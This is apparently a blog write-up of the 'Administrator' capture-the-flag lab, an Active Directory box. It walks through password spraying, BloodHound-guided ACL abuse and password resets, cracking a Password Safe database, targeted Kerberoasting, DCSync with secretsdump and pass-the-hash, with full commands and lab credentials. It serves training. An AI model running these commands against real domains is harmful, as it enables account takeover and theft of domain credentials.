+++
date = '2026-12-28T23:44:04+01:00'
draft = false
title = 'Administrator Writeup EN'
+++

**Author**: **`joy.scd01`**

**Date**: **`30/01/2025`**

![pwn.png](/images/imgs_administrator/pwn.png)

---
# Introduction

_**Administrator**_ is a **Medium-rated Active Directory** environment, and it's an assumed-breach box: you start with the low-privileged domain account (**`Olivia`**). What follows is a long chain of ACL abuse, password resets, and credential reuse across services.

The path winds through **BloodHound**-mapped ACLs to reset two different users' passwords in sequence, pivots through an FTP share holding a **Password Safe** database, cracks that database's master password to recover a plaintext credential buried inside it, and finally lands on a **GenericWrite** edge that opens the door to **Targeted Kerberoasting** and a straight **DCSync** to root. Nothing here is individually exotic, but the box does a good job of forcing you to actually follow the graph instead of guessing.

---
# Techniques Used

- **Password Spraying (credential reuse)**
- **BloodHound AD Mapping**
- **ACL Abuse (GenericAll / ForceChangePassword)**
- **Password Reset via net rpc**
- **FTP Credential Reuse**
- **Password Safe (.psafe3) Database Cracking**
- **GenericWrite Abuse via Targeted Kerberoasting**
- **DCSync**
- **Pass-the-Hash**

---
# Enumeration

## nmap

```bash
nmap -p- administrator -Pn
```

```text
PORT      STATE SERVICE
21/tcp    open  ftp
53/tcp    open  domain
88/tcp    open  kerberos-sec
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
389/tcp   open  ldap
445/tcp   open  microsoft-ds
464/tcp   open  kpasswd5
593/tcp   open  http-rpc-epmap
636/tcp   open  ldapssl
3268/tcp  open  globalcatLDAP
3269/tcp  open  globalcatLDAPssl
5985/tcp  open  wsman
9389/tcp  open  adws
47001/tcp open  winrm
```

```bash
nmap -sC -sV administrator -Pn
```

```text
PORT     STATE SERVICE       VERSION
21/tcp   open  ftp           Microsoft ftpd
| ftp-syst:
|_  SYST: Windows_NT
53/tcp   open  domain        Simple DNS Plus
88/tcp   open  kerberos-sec  Microsoft Windows Kerberos (server time: 2026-12-15 20:11:05Z)
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: administrator.htb, Site: Default-First-Site-Name)
3269/tcp open  tcpwrapped
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
Service Info: Host: DC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-time:
|   date: 2026-12-15T20:11:09
|_  start_date: N/A
|_clock-skew: 7h00m03s
| smb2-security-mode:
|   3.1.1:
|_    Message signing enabled and required
```

I added **`administrator.htb`** and **`dc.administrator.htb`** to **`/etc/hosts`**.

## FTP Enumeration

Anonymous authentication was disabled on FTP, so nothing to grab here yet.

## SMB Enumeration

Starting with **`Olivia`**'s credentials:

```bash
nxc smb administrator.htb -u Olivia -p 'ichliebedich' --shares
```

![smb.png](/images/imgs_administrator/smb.png)

Three shares readable: **`IPC$`**, **`NETLOGON`** and **`SYSVOL`**. The first two were empty, nothing to find there.

```bash
nxc smb administrator.htb -u Olivia -p 'ichliebedich' --users
```

![users.png](/images/imgs_administrator/users.png)

This returned the full domain userlist:

```text
emily
olivia
michael
benjamin
ethan
alexander
emma
krbtgt
administrator
```

Assuming **password reuse**, I sprayed **`Olivia`**'s password against the whole list:

```bash
nxc smb administrator.htb -u users.txt -p 'ichliebedich' --continue-on-success
```

![spray_fail.png](/images/imgs_administrator/spray_fail.png)

Nothing. I also tried the classic **`username:username`** pattern:

```bash
nxc smb administrator.htb -u users.txt -p users.txt --continue-on-success
```

Still nothing.

## Kerberos

With no **password reuse** hits, I tried a **Kerberoasting** pass:

```bash
GetUserSPNs.py administrator.htb/Olivia:"ichliebedich" -dc-ip <DC_IP>
```

No entries found.

---
# Initial Foothold | ACL Abuse Chain

With the easy wins exhausted, I mapped the domain with **BloodHound**:

```bash
bloodhound-python -u Olivia -p 'ichliebedich' -ns 10.129.1.204 -d administrator.htb -c all --zip
```

![harvest.png](/images/imgs_administrator/harvest.png)

The graph showed a short ACL chain starting from **`Olivia`**:

![hound1.png](/images/imgs_administrator/hound1.png)

- **`Olivia`** has **`GenericAll`** over **`Michael`**.

![hound2.png](/images/imgs_administrator/hound2.png)

- **`Michael`** has **`ForceChangePassword`** over **`Benjamin`**, who belongs to the **`SHARE MODERATORS`** group.

![hound3.png](/images/imgs_administrator/hound3.png)

**`SHARE MODERATORS`** isn't a default AD group, so I didn't immediately know what it would unlock, but the path was clear enough to follow it anyway.

First, I used the **`GenericAll`** to reset **`Michael`**'s password:

```bash
net rpc password "Michael" "Stars1%" -U "ADMINISTRATOR.HTB"/"Olivia"%"ichliebedich" -S "DC.ADMINISTRATOR.HTB"
```

Validated the new credentials:

```bash
nxc smb administrator.htb -u michael -p 'Stars1%'
```

![passchange.png](/images/imgs_administrator/passchange.png)

They worked, but **`Michael`** had no remote or FTP access of his own. So I moved to the second link in the chain, using **`Michael`**'s **`ForceChangePassword`** right over **`Benjamin`**:

```bash
net rpc password "Benjamin" 'Stars1%' -U "ADMINISTRATOR.HTB"/"Michael"%"Stars1%" -S "dc.administrator.htb"
```

Still no remote shell access, but this time the credentials worked on FTP, which is exactly what **`SHARE MODERATORS`** turned out to gate.

---
# Lateral Movement | Password Safe Database Cracking

![ftp.png](/images/imgs_administrator/ftp.png)

Logging into FTP as **`Benjamin`**, I found a file named **`Backup.psafe3`**.

**Note**: _**`.psafe3`** is the database format used by **Password Safe**. The entire archive is protected by a single master password derived through **SHA-256**, crackable with **hashcat** mode **`5200`**._

I downloaded it and cracked the master password with hashcat:

```bash
hashcat -m 5200 Backup.psafe3 /usr/share/wordlists/rockyou.txt
```

![psafec.png](/images/imgs_administrator/psafec.png)

With the master password, I opened the database and found **`Emily`**'s plaintext password stored inside. 

![db.png](/images/imgs_administrator/db.png)

That was enough to get a full shell:

```bash
evil-winrm -i administrator.htb -u emily -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```

![userf.png](/images/imgs_administrator/userf.png)

**User flag obtained.**

---
# Privilege Escalation | Targeted Kerberoasting & DCSync

Back in **BloodHound**, I found the path to full domain compromise from **`Emily`**:

![hound4.png](/images/imgs_administrator/hound4.png)

- **`Emily`** has **`GenericWrite`** over **`Ethan`**.

![hound5.png](/images/imgs_administrator/hound5.png)

- **`Ethan`** has **`GetChangesAll`** (**DCSync**) rights over the domain itself.

**`Emily`**'s **`GenericWrite`** is enough to add a temporary SPN to **`Ethan`**, who doesn't normally have one, making him Kerberoastable on demand.

```bash
sudo ntpdate administrator.htb && python3 targetedKerberoast.py -v -d 'administrator.htb' -u 'emily' -p 'UXLCI5iETUsIBoFVTj8yQFKoHjXmb'
```

![kerberoast.png](/images/imgs_administrator/kerberoast.png)

I cracked the resulting TGS with **John**:

```bash
john --format=krb5tgs ethan.hash --wordlist=/usr/share/wordlists/rockyou.txt
```

![cracked.png](/images/imgs_administrator/cracked.png)

The domain's hashes were one command away:

```bash
secretsdump.py 'administrator.htb'/'ethan':'limpbizkit'@'DC.ADMINISTRATOR.HTB'
```

![dcsync.png](/images/imgs_administrator/dcsync.png)

I passed **`Administrator`**'s hash straight into WinRM:

```bash
evil-winrm -i administrator.htb -u Administrator -H '<hash>'
```

![root.png](/images/imgs_administrator/root.png)

**Root flag obtained.**

---
# Final Thoughts

Overall I found **Administrator** pretty straightforward: it earns its **Medium** rating almost purely from the length of the exploitation chain. No single step is particularly tricky on its own (two password resets, a Password Safe database to crack, and a GenericWrite abuse at the end); the real work is just following the thread **BloodHound** draws from one user to the next.
